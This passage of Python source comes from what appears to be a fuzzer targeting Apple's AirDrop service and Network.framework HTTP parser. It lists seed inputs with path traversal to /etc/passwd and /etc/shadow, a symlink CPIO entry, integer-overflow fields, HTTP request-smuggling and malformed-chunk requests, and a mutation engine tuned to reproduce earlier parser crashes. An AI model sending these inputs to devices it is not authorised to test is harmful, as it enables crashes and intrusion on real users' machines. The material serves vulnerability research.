                b"Content-Type: application/octet-stream\r\n"
                b"Connection: keep-alive\r\n\r\n"
            ) + dp_keyed_discover,
            origin="seed",
        ))
    except Exception:
        pass

    # DP3: Ask with embedded file metadata — targets SFAirDropTransferMetaData
    dp_ask_meta = {
        "SenderComputerName": "DP3-Meta",
        "SenderModelName": "MacBookPro18,3",
        "SenderID": str(_uuid.uuid4()).upper(),
        "BundleID": "com.apple.finder",
        "Files": [
            {
                "FileName": "test.txt",
                "FileType": "public.plain-text",
                "FileBomPath": "/tmp/test.txt",
                "FileIsDirectory": False,
                "ConvertMediaFormats": False,
            },
            {
                "FileName": "../../../etc/passwd",  # path traversal
                "FileType": "public.data",
                "FileBomPath": "/../../../etc/shadow",
                "FileIsDirectory": False,
            },
        ],
        "Icon": b"\x89PNG\r\n\x1a\n" + b"\x00" * 500,  # icon parsing
    }
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=dp_ask_meta,
        origin="seed",
    ))

    # DP4: Ask with extreme integer values — tests integer overflow in allocation
    dp_ask_overflow = {
        "SenderComputerName": "DP4-IntOverflow",
        "BundleID": "com.apple.finder",
        "Files": [{"FileName": "x.bin", "FileType": "public.data"}],
        "FileCount": 0x7FFFFFFFFFFFFFFF,   # max int64
        "TotalBytes": 0xFFFFFFFFFFFFFFFF,   # max uint64
        "SenderCapabilities": 0xFFFFFFFF,
    }
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data=dp_ask_overflow,
        origin="seed",
    ))

    # DP5: Discover with deeply nested plist structure
    dp_nested = {"SenderComputerName": "DP5-Nested", "BundleID": "com.apple.finder"}
    inner = {"key": "value"}
    for i in range(50):
        inner = {f"level{i}": inner}
    dp_nested["Nested"] = inner
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data=dp_nested,
        origin="seed",
    ))

    # DP6: Discover with binary data in string fields — type confusion
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": b"\xff\xfe" + b"\x00\x41" * 500,  # UTF-16
            "SenderModelName": b"\x00" * 256,
            "SenderID": b"\xff" * 36,
            "BundleID": b"\x80" * 100,
            "SenderRecordData": b"\x30\x80" + b"\xff" * 100000,  # indefinite-length DER
        },
        origin="seed",
    ))

    # DP7: Ask where every value is the wrong plist type
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "SenderComputerName": 42,        # should be string
            "SenderModelName": True,          # should be string
            "SenderID": b"\x00" * 16,         # should be string UUID
            "BundleID": [1, 2, 3],            # should be string
            "Files": "not-an-array",          # should be array
            "Icon": {"not": "data"},          # should be bytes
            "SenderCapabilities": "string",   # should be int
        },
        origin="seed",
    ))

    # DP8: Upload with malformed CPIO — corrupted header fields
    dp_bad_cpio = bytearray(build_cpio("test.txt", b"payload\n"))
    # Corrupt the file size field in the odc header (6 bytes at offset 59)
    if len(dp_bad_cpio) > 76:
        dp_bad_cpio[59:65] = b"999999"  # Huge file size in odc format
    dp_bad_dvzip = dvzip_compress(bytes(dp_bad_cpio))
    seeds.append(AirDropInput(
        endpoint="Upload",
        raw_bytes=(
            b"POST /Upload HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/x-apple-aspen-dvzip\r\n"
            b"Connection: keep-alive\r\n\r\n"
            + _chunked_encode(dp_bad_dvzip)
        ),
        origin="seed",
    ))

    # DP9: Upload with symlink in CPIO (symlink resolution attack)
    # odc format header for symlink (mode 0120777)
    dp_symlink_hdr = (
        b"070707"                    # magic
        b"000000"                    # dev
        b"000001"                    # ino
        b"120777"                    # mode: symlink
        b"000000"                    # uid
        b"000000"                    # gid
        b"000001"                    # nlink
        b"000000"                    # rdev
        b"00000000000"              # mtime
        b"000016"                    # namesize (len("evil_symlink\0") = 13... adjust)
    )
    dp_symlink_name = b"evil_link\x00"
    dp_symlink_target = b"/etc/passwd\x00"
    dp_symlink_namesize = f"{len(dp_symlink_name):06o}".encode()
    dp_symlink_filesize = f"{len(dp_symlink_target):011o}".encode()
    dp_symlink_entry = (
        b"070707"
        b"000000"
        b"000002"
        b"120777"
        b"000000"
        b"000000"
        b"000001"
        b"000000"
        b"00000000000"
        + dp_symlink_namesize
        + dp_symlink_filesize
        + dp_symlink_name
        + dp_symlink_target
    )
    dp_trailer = (
        b"070707"
        b"000000"
        b"000000"
        b"000000"
        b"000000"
        b"000000"
        b"000001"
        b"000000"
        b"00000000000"
        b"000013"
        b"00000000000"
        b"TRAILER!!!\x00\x00\x00"
    )
    dp_symlink_cpio = dp_symlink_entry + dp_trailer
    dp_symlink_dvzip = dvzip_compress(dp_symlink_cpio)
    seeds.append(AirDropInput(
        endpoint="Upload",
        raw_bytes=(
            b"POST /Upload HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/x-apple-aspen-dvzip\r\n"
            b"Connection: keep-alive\r\n\r\n"
            + _chunked_encode(dp_symlink_dvzip)
        ),
        origin="seed",
    ))

    # DP10: Discover with massive (1MB) SenderRecordData — heap pressure
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={
            "SenderComputerName": "DP10-HeapPressure",
            "BundleID": "com.apple.finder",
            "SenderRecordData": b"\x30\x82\xff\xff" + b"\x41" * (1024 * 1024),
        },
        origin="seed",
    ))

    # ── V21: Network.framework HTTP parser targeted seeds ─────
    # Based on V20 crash analysis:
    #   C2: SIGSEGV NULL+0x300 in nw_protocol_http1_connect → llhttp parser
    #   C3: SIGTRAP in nw_http_fields_get_count (assertion in HTTP field parsing)
    # These seeds specifically target body framing, chunked state machine,
    # and header field parsing bugs in Network.framework.

    # NF1: CL + chunked conflict — classic HTTP request smuggling
    # nw_protocol_http1 must choose between CL and TE; disagreement = state confusion
    nf_body = plistlib.dumps({"SenderComputerName": "NF1"}, fmt=plistlib.FMT_BINARY)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(nf_body)).encode() + b"\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: keep-alive\r\n\r\n"
            + hex(len(nf_body))[2:].encode() + b"\r\n"
            + nf_body + b"\r\n"
            b"0\r\n\r\n"
        ),
        origin="seed",
    ))

    # NF2: Chunked with no final chunk — state machine hangs at incomplete
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: keep-alive\r\n\r\n"
            + hex(len(nf_body))[2:].encode() + b"\r\n"
            + nf_body + b"\r\n"
            # deliberately missing "0\r\n\r\n" — incomplete message
        ),
        origin="seed",
    ))

    # NF3: Chunked with data after zero-chunk (C3 trigger: nw_http1_on_message_complete)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: keep-alive\r\n\r\n"
            b"5\r\nhello\r\n"
            b"0\r\n\r\n"
            b"EXTRA DATA AFTER ZERO CHUNK\r\n"
            b"POST /Ask HTTP/1.1\r\nHost: localhost\r\n\r\n"
        ),
        origin="seed",
    ))

    # NF4: obs-fold (continuation) header — targets nw_http_fields parsing
    # RFC 7230 obsolete line folding: header value continues on next line with SP/HT
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(nf_body)).encode() + b"\r\n"
            b"X-Folded: value1\r\n"
            b" continued-value2\r\n"       # obs-fold with SP
            b"\tcontinued-value3\r\n"      # obs-fold with HT
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + nf_body,
        origin="seed",
    ))

    # NF5: Content-Length with leading zeros + sign (llhttp edge cases)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: 00000" + str(len(nf_body)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + nf_body,
        origin="seed",
    ))

    # NF6: CL negative — "Content-Length: -1" (integer parsing confusion)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: -1\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + nf_body,
        origin="seed",
    ))

    # NF7: Multiple Transfer-Encoding headers (TE stacking)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Transfer-Encoding: identity\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
            b"5\r\nhello\r\n0\r\n\r\n"
        ),
        origin="seed",
    ))

    # NF8: Empty header name — ":\r\n" (crashes some HTTP parsers)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b": empty-name-header\r\n"
            b"Content-Length: " + str(len(nf_body)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + nf_body,
        origin="seed",
    ))

    # NF9: Null byte in header value — C string truncation vs HTTP parsing
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(nf_body)).encode() + b"\x00\x00\x00999999\r\n"
            b"X-Null: before\x00after\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + nf_body,
        origin="seed",
    ))

    # NF10: HTTP/0.9 request (no headers, no status — ancient protocol)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=b"GET /Discover\r\n",
        origin="seed",
    ))

    # NF11: Chunk extension overflow — chunk-ext field after chunk size
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
            b"5;ext=" + b"X" * 8000 + b"\r\n"
            b"hello\r\n"
            b"0\r\n\r\n"
        ),
        origin="seed",
    ))

    # NF12: Body with mixed line endings (LF-only, CR-only, CRLF)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\n"    # LF only (no CR)
            b"Host: localhost\n"
            b"Content-Length: " + str(len(nf_body)).encode() + b"\n"
            b"Content-Type: application/octet-stream\n"
            b"Connection: close\n\n"
        ) + nf_body,
        origin="seed",
    ))

    # NF13: h2c upgrade attempt (HTTP/2 cleartext upgrade)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"GET /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Connection: Upgrade, HTTP2-Settings\r\n"
            b"Upgrade: h2c\r\n"
            b"HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA\r\n"
            b"\r\n"
        ),
        origin="seed",
    ))

    # NF14: WebSocket upgrade attempt
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"GET /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Upgrade: websocket\r\n"
            b"Connection: Upgrade\r\n"
            b"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
            b"Sec-WebSocket-Version: 13\r\n"
            b"\r\n"
        ),
        origin="seed",
    ))

    # NF15: Chunked with signed/overflow chunk size (C2 pattern)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
            b"7FFFFFFFFFFFFFFF\r\n"  # INT64_MAX chunk size
            + nf_body[:16] + b"\r\n"
            b"0\r\n\r\n"
        ),
        origin="seed",
    ))

    # NF16: Expect: 100-continue with body framing conflict
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Expect: 100-continue\r\n"
            b"Content-Length: " + str(len(nf_body)).encode() + b"\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: keep-alive\r\n\r\n"
        ),  # No body! Server waits for 100-continue, but CL+TE disagree
        origin="seed",
    ))

    # NF17: Double request line (parser state confusion)
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"POST /Ask HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: " + str(len(nf_body)).encode() + b"\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
        ) + nf_body,
        origin="seed",
    ))

    # NF18: Connection-level attack seed — split send mode
    # Exercises nw_protocol_http1 incremental parsing
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={"SenderComputerName": "NF18-Split", "BundleID": "com.apple.finder"},
        conn_mode="split",
        origin="seed",
    ))

    # NF19: Connection-level attack seed — pipeline mode
    seeds.append(AirDropInput(
        endpoint="Ask",
        plist_data={
            "TransferID": {"id": str(_uuid.uuid4()).upper()},
            "TransferType": {"files": {}},
            "SenderComputerName": "NF19-Pipeline",
            "BundleID": "com.apple.finder",
            "Files": [{"FileName": "pipe.txt", "FileType": "public.data",
                        "FileSize": 10, "FileBomPath": "./pipe.txt",
                        "FileIsDirectory": False}],
            "Items": [],
        },
        conn_mode="pipeline",
        origin="seed",
    ))

    # NF20: Connection-level attack seed — half-close
    seeds.append(AirDropInput(
        endpoint="Discover",
        plist_data={"SenderComputerName": "NF20-HalfClose", "BundleID": "com.apple.finder"},
        conn_mode="halfclose",
        origin="seed",
    ))

    # NF21: Rapid-fire multi-message (30 tiny requests in one send)
    nf_multi = b""
    for i in range(30):
        nf_multi += (
            f"POST /Discover HTTP/1.1\r\n"
            f"Host: localhost\r\n"
            f"Content-Length: 0\r\n"
            f"X-Seq: {i}\r\n"
            f"Connection: keep-alive\r\n\r\n"
        ).encode()
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=nf_multi,
        origin="seed",
    ))

    # NF22: Trailer headers after chunked body
    seeds.append(AirDropInput(
        endpoint="Discover",
        raw_bytes=(
            b"POST /Discover HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"Trailer: X-Checksum\r\n"
            b"Content-Type: application/octet-stream\r\n"
            b"Connection: close\r\n\r\n"
            b"5\r\nhello\r\n"
            b"0\r\n"
            b"X-Checksum: " + b"A" * 4000 + b"\r\n"  # large trailer
            b"\r\n"
        ),
        origin="seed",
    ))

    return seeds


# ─── Mutation Stage ───────────────────────────────────────────

class MutationEngine:
    """
    Selects and applies protocol-aware mutations.

    Mutation stages (inspired by AFL):
      1. Deterministic: walk through each field systematically
      2. Havoc: random byte-level mutations
      3. Splice: combine two corpus entries
      4. Protocol-specific: plist/CPIO/DVZip/HTTP layer mutations

    V5: Removed cross-endpoint splicing and aggressive stacking (caused
    49.8% edge regression in V4). Added time-based stall detection,
    stall-triggered restarts, and adaptive layer rotation.

    V6: Added DER/X.509 mutator for SenderRecordData parsing, plist
    format confusion (XML/OpenStep/JSON), semantic field conflicts,
    field explosion, CPIO namesize desync, hardlink attacks, and 11
    new RE-targeted seeds. Total 7 mutation layers.

    V9: Added structured plist splicing (merge fields from two corpus
    entries), I2S/Redqueen byte patching using CmpLog pairs, response-hash
    synthetic edges, and MOpt-style adaptive layer weighting.
    """

    def __init__(self):
        self.plist = PlistMutator()
        self.cpio = CPIOMutator()
        self.dvzip = DVZipMutator()
        self.http = HTTPMutator()
        self.havoc = HavocMutator()
        self.bplist = BplistMutator()
        self.der = DERMutator()
        self.xpc = XPCMutator()
        self.memcorrupt = MemCorruptMutator()

        # CmpLog dictionary: comparison tokens from Frida hooks
        # Pre-seeded with key strings from sharingd binary; augmented at runtime
        self.dictionary: list[bytes] = list(AIRDROP_DICT)
        self._dict_sync_needed = True   # sync static dict to havoc on first run

        # V9: I2S comparison pairs queue — fed from executor CmpLog
        self._i2s_pairs: list[tuple[bytes, bytes]] = []

        # V9: MOpt adaptive weights — track per-layer edge discovery
        self._layer_attempts: dict[str, int] = {}
        self._layer_hits: dict[str, int] = {}
        self._mopt_update_counter = 0
        self._mopt_update_interval = 500  # recompute every 500 execs

        # V21: Layer weights rebalanced for Network.framework HTTP parser focus.
        # V20 crash analysis proved HTTP-layer bugs hit Network.framework's
        # nw_protocol_http1 parser — shared by ALL macOS/iOS processes.
        # HTTP weight boosted from 8→14.
        self._base_weights = {
            "plist": 16,      # Plist field-level mutations
            "bplist": 10,     # Raw bplist byte corruption
            "cpio": 10,       # CPIO path traversal & size issues
            "dvzip": 8,       # DVZip decompression
            "http": 14,       # V21: BOOSTED — Network.fw HTTP parser (was 8)
            "havoc": 10,      # V21: Slightly reduced (was 12) to make room
            "der": 10,        # DER/X.509 SenderRecordData fuzzing
            "memcorrupt": 22, # V21: Slightly reduced (was 24)
            "xpc": 0,         # XPC mutations — activated in XPC mode via _pick_layer
        }

        # Time-based stall detection (wall clock, not per-iteration)
        self._last_edge_count = 0
        self._last_edge_time = time.time()
        self._stall_seconds = 0.0       # seconds since last new edge
        self._needs_restart = False      # signal to fuzzer loop
        self._needs_reseed = False       # signal to re-run seeds after restart
        self._layer_rotation = 0        # rotation index for stall cycles

        # Minimal stacking: 2% base, 5% absolute max (V4 lesson: over-stacking kills coverage)
        self._stack_rate = 0.02
        self._last_layer = "havoc"  # Track last used layer for MOpt

    def mutate(self, entry: CorpusEntry, corpus: Corpus) -> AirDropInput:
        """Generate one mutated input from a corpus entry."""
        inp = entry.input

        try:
            # V14: For sequence inputs, 50% chance to mutate a specific step
            if inp.sequence_steps and random.random() < 0.50:
                return self._mutate_sequence_step(inp, corpus)

            # V9: Structured plist splice — 10% chance when corpus > 1
            if random.random() < 0.10 and len(corpus.entries) > 1:
                other = random.choice(corpus.entries)
                spliced = self.plist_splice(entry, other)
                if spliced is not None:
                    self._last_layer = "splice"
                    return spliced

            # Pick primary mutation layer (may be rotated during stall)
            layer = self._pick_layer(inp)
            self._last_layer = layer

            # Apply primary mutation
            result = self._apply_layer(layer, inp, corpus)

            # Guard against None returns from mutators
            if result is None:
                result = copy.deepcopy(inp)
                result.origin = "mutated"
                result.mutation_log.append("fallback:none_guard")

            # Dictionary-guided token injection: 3% rate, filtered for validity
            _STRUCTURAL_KEYS = {"TransferID", "TransferType", "Files", "Items",
                                "FileIcon", "SmallFileIcon", "SenderRecordData"}
            if self.dictionary and random.random() < 0.03 and isinstance(result.plist_data, dict):
                token = random.choice(self.dictionary)
                try:
                    token_str = token.decode("utf-8", errors="strict")
                except Exception:
                    token_str = None
                safe_keys = [k for k in result.plist_data.keys()
                             if k not in _STRUCTURAL_KEYS]
                if safe_keys and token_str:
                    target_key = random.choice(safe_keys)
                    old_val = result.plist_data[target_key]
                    if isinstance(old_val, str):
                        result.plist_data[target_key] = token_str
                        result.mutation_log.append(f"dict:replace_str({target_key})")
                elif safe_keys and token:
                    target_key = random.choice(safe_keys)
                    old_val = result.plist_data[target_key]
                    if isinstance(old_val, bytes):
                        result.plist_data[target_key] = token
                        result.mutation_log.append(f"dict:replace_bytes({target_key})")

            # Minimal stacking: 2% base rate (only havoc on top of structure-aware)
            if random.random() < self._stack_rate and layer != "havoc":
                stacked_result = self._apply_layer("havoc", result, corpus,
                                                   num_override=1)
                if stacked_result is not None:
                    result = stacked_result
                    result.mutation_log.append("stacked:havoc")

            # V14: Sequence wrapping — wrap single-step inputs in protocol sequences
            # 15% chance for Ask/Upload to be wrapped in a Discover→... chain
            if not result.sequence_steps and random.random() < 0.15:
                result = self._maybe_wrap_sequence(result)

            # V18d: Post-encode wire-byte corruption — 20% chance (was 5%).
            # This is our best SIGSEGV strategy: encode the input to wire
            # format, then corrupt HTTP framing. The plist body stays valid
            # (no SIGTRAP), but HTTP parsing can SIGSEGV.
            if (result.raw_bytes is None and random.random() < 0.20):
                result = self._post_encode_corrupt(result)

            # V21: Connection-level attack mode — 12% chance to use a
            # non-normal connection mode. These exercise Network.framework's
            # incremental HTTP parser (nw_protocol_http1) state machine.
            # C2 crash (SIGSEGV in nw_protocol_http1_connect) was triggered
            # by unusual connection patterns.
            if random.random() < 0.12:
                result.conn_mode = random.choice([
                    "split", "split", "split",       # 3/10: most useful, tests incremental parse
                    "pipeline", "pipeline",           # 2/10: tests request queuing
                    "doublesend", "doublesend",        # 2/10: tests re-entrancy
                    "halfclose",                      # 1/10: tests incomplete message cleanup
                    "slow",                           # 1/10: tests byte-by-byte parsing
                    "reset",                          # 1/10: tests in-flight cleanup
                ])
                result.mutation_log.append(f"conn:{result.conn_mode}")
            else:
                result.conn_mode = "normal"

            return result
        except RecursionError:
            # Deeply nested structures can blow Python's stack during deepcopy.
            # Fall back to a simple havoc mutation on a fresh copy.
            fallback = AirDropInput(
                endpoint=inp.endpoint,
                plist_data={"SenderComputerName": "Mac"},
                origin="mutated",
                mutation_log=["fallback:recursion_guard"],
            )
            return self.havoc.mutate(fallback)

    def _apply_layer(self, layer: str, inp: AirDropInput, corpus: Corpus,
                     num_override: int = None) -> AirDropInput:
        """Apply a mutation layer to an input."""
        # Lazy sync CmpLog dictionary tokens to havoc mutator (O(1) amortized)
        if self._dict_sync_needed and self.dictionary:
            existing = set(self.havoc.dictionary)
            for t in self.dictionary:
                if t not in existing:
                    self.havoc.dictionary.append(t)
                    existing.add(t)
            self._dict_sync_needed = False

        try:
            if layer == "plist":
                n = num_override or random.randint(1, 2)
                return self.plist.mutate(inp, num_mutations=n)
            elif layer == "bplist":
                n = num_override or random.randint(1, 2)
                return self.bplist.mutate(inp, num_mutations=n)
            elif layer == "cpio":
                n = num_override or random.randint(1, 2)
                return self.cpio.mutate(inp, num_mutations=n)
            elif layer == "dvzip":
                n = num_override or random.randint(1, 2)
                return self.dvzip.mutate(inp, num_mutations=n)
            elif layer == "http":
                n = num_override or random.randint(1, 2)
                return self.http.mutate(inp, num_mutations=n)
            elif layer == "der":
                n = num_override or random.randint(1, 2)
                return self.der.mutate(inp, num_mutations=n)
            elif layer == "xpc":
                n = num_override or random.randint(1, 2)
                return self.xpc.mutate(inp, num_mutations=n)
            elif layer == "memcorrupt":
                return self.memcorrupt.mutate(inp)
            elif layer == "havoc":
                if random.random() < 0.2 and len(corpus.entries) > 1:
                    other = random.choice(corpus.entries)
                    spliced = self.havoc.splice(inp, other.input)
                    return self.havoc.mutate(spliced)
                return self.havoc.mutate(inp)
            else:
                return self.havoc.mutate(inp)
        except Exception:
            # Fallback: return a deep copy with havoc
            return self.havoc.mutate(inp)

    # ── V9: I2S (Input-to-State) Redqueen byte patching ──────────

    def i2s_mutate(self, inp: AirDropInput, wire_bytes: bytes) -> list[AirDropInput]:
        """Generate I2S candidates by patching input bytes using CmpLog pairs.

        For each (op1, op2) pair where op1 appears in the wire_bytes,
        create a variant with op1 replaced by op2. This directly solves
        comparison checks that gate new code paths.

        Returns a list of candidate inputs (may be empty).
        """
        if not self._i2s_pairs:
            return []

        candidates = []
        # Take up to 16 pairs per round to avoid excessive computation
        pairs = self._i2s_pairs[:16]

        for op1, op2 in pairs:
            # Byte-level I2S: search wire_bytes for op1, patch with op2
            if len(op1) >= 2 and op1 in wire_bytes:
                # Found op1 in wire bytes — this comparison is input-dependent
                # Create a patched variant via plist value substitution
                patched = self._i2s_patch_plist(inp, op1, op2)
                if patched is not None:
                    patched.mutation_log.append(
                        f"i2s:plist_patch({len(op1)}B→{len(op2)}B)"
                    )
                    candidates.append(patched)
                    if len(candidates) >= 4:
                        break  # Cap I2S candidates per iteration

            # Also try the reverse: if op2 is in wire and op1 is the target
            if len(op2) >= 2 and op2 in wire_bytes and len(candidates) < 4:
                patched = self._i2s_patch_plist(inp, op2, op1)
                if patched is not None:
                    patched.mutation_log.append(
                        f"i2s:plist_patch_rev({len(op2)}B→{len(op1)}B)"
                    )
                    candidates.append(patched)
                    if len(candidates) >= 4:
                        break

        return candidates

    def _i2s_patch_plist(self, inp: AirDropInput,
                         find: bytes, replace: bytes) -> Optional[AirDropInput]:
        """V11: Deep I2S patch — recurse into nested dicts/lists, also
        patch CPIO filenames, HTTP headers, and file_content.

        Searches ALL string/bytes values in the input for `find`, replaces
        first occurrence with `replace`. Returns None if no match found.
        """
        if not isinstance(inp.plist_data, dict) and not inp.file_content and not inp.cpio_entries:
            return None

        try:
            find_str = find.decode("utf-8", errors="strict")
            replace_str = replace.decode("utf-8", errors="strict")
        except (UnicodeDecodeError, ValueError):
            find_str = None
            replace_str = None

        result = copy.deepcopy(inp)
        result.origin = "mutated"
        patched = False

        # V11: Recursive plist patching
        def patch_value(val):
            nonlocal patched
            if patched:
                return val
            if isinstance(val, str) and find_str and find_str in val:
                patched = True
                return val.replace(find_str, replace_str, 1)
            elif isinstance(val, bytes) and find in val:
                patched = True
                return val.replace(find, replace, 1)
            elif isinstance(val, dict):
                for k in list(val.keys()):
                    val[k] = patch_value(val[k])
            elif isinstance(val, list):
                for i in range(len(val)):
                    val[i] = patch_value(val[i])
            return val

        if isinstance(result.plist_data, dict):
            for key in list(result.plist_data.keys()):
                if patched:
                    break
                result.plist_data[key] = patch_value(result.plist_data[key])

        # V11: Also patch file_content
        if not patched and result.file_content and find in result.file_content:
            result.file_content = result.file_content.replace(find, replace, 1)
            patched = True

        # V11: Also patch CPIO entry filenames
        if not patched and result.cpio_entries:
            for i, (name, data, mode) in enumerate(result.cpio_entries):
                if patched:
                    break
                if isinstance(name, str) and find_str and find_str in name:
                    result.cpio_entries[i] = (name.replace(find_str, replace_str, 1), data, mode)
                    patched = True
                elif isinstance(data, bytes) and find in data:
                    result.cpio_entries[i] = (name, data.replace(find, replace, 1), mode)
                    patched = True

        # V11: Also patch HTTP headers
        if not patched and result.http_headers:
            for k in list(result.http_headers.keys()):
                v = result.http_headers[k]
                if isinstance(v, str) and find_str and find_str in v:
                    result.http_headers[k] = v.replace(find_str, replace_str, 1)
                    patched = True
                    break

        return result if patched else None

    def feed_i2s_pairs(self, pairs: list[tuple[bytes, bytes]]):
        """Feed I2S comparison pairs from executor CmpLog."""
        self._i2s_pairs.extend(pairs)
        # Cap total pairs
        if len(self._i2s_pairs) > 256:
            self._i2s_pairs = self._i2s_pairs[-128:]

    # ── V9: Structured plist splicing ─────────────────────────────

    def plist_splice(self, entry1: CorpusEntry, entry2: CorpusEntry) -> Optional[AirDropInput]:
        """Merge random plist fields from entry2 into entry1.

        Only splices entries with the same endpoint to maintain protocol
        validity. Takes 30-60% of entry2's keys and overwrites entry1's.
        """
        inp1 = entry1.input
        inp2 = entry2.input

        # Only splice same-endpoint entries (cross-endpoint caused V4 regression)
        if inp1.endpoint != inp2.endpoint:
            return None

        if not isinstance(inp1.plist_data, dict) or not isinstance(inp2.plist_data, dict):
            return None

        if not inp2.plist_data:
            return None

        try:
            result = copy.deepcopy(inp1)
            result.origin = "mutated"

            # Pick 30-60% of keys from entry2
            keys2 = list(inp2.plist_data.keys())
            n_transplant = max(1, random.randint(
                len(keys2) * 3 // 10,
                len(keys2) * 6 // 10 + 1
            ))
            transplant_keys = random.sample(keys2, min(n_transplant, len(keys2)))

            for key in transplant_keys:
                result.plist_data[key] = copy.deepcopy(inp2.plist_data[key])

            result.mutation_log.append(
                f"splice:plist({len(transplant_keys)} keys from {inp2.endpoint})"
            )

            # For Upload: also splice cpio_entries if both have them
            if (inp1.endpoint == "Upload" and
                hasattr(inp1, 'cpio_entries') and hasattr(inp2, 'cpio_entries') and
                inp1.cpio_entries and inp2.cpio_entries and
                random.random() < 0.5):
                # Take some cpio entries from entry2
                n_cpio = random.randint(1, max(1, len(inp2.cpio_entries) // 2))
                extra = random.sample(inp2.cpio_entries,
                                      min(n_cpio, len(inp2.cpio_entries)))
                result.cpio_entries = (result.cpio_entries or []) + copy.deepcopy(extra)
                result.mutation_log.append(f"splice:cpio({n_cpio} entries)")

            return result
        except (RecursionError, Exception):
            return None

    # ── V14: Protocol sequence generation ─────────────────────────

    def _maybe_wrap_sequence(self, inp: AirDropInput) -> AirDropInput:
        """Wrap a single-step input in a protocol sequence chain.

        V14: The AirDrop protocol is stateful — Upload processing requires
        a prior Ask with matching TransferID. By wrapping mutated Ask/Upload
        inputs in Discover→Ask→Upload chains, we unlock the entire Upload
        processing surface (DVZip, CPIO, image parsers, media converters).

        Rules:
        - Ask inputs: prepend Discover step (50%) or append Upload step (50%)
        - Upload inputs: prepend Ask step (70%) or Discover→Ask chain (30%)
        - Discover inputs: append Ask step (60%) or Ask→Upload chain (40%)
        - Sequence inputs: mutate a random step
        """
        import uuid as _uuid

        try:
            if inp.endpoint == "Ask":
                if random.random() < 0.5:
                    # Prepend Discover
                    discover = AirDropInput(
                        endpoint="Discover",
                        plist_data={
                            "SenderComputerName": "Mac",
                            "BundleID": "com.apple.finder",
                            "SenderModelName": "MacBookPro18,3",
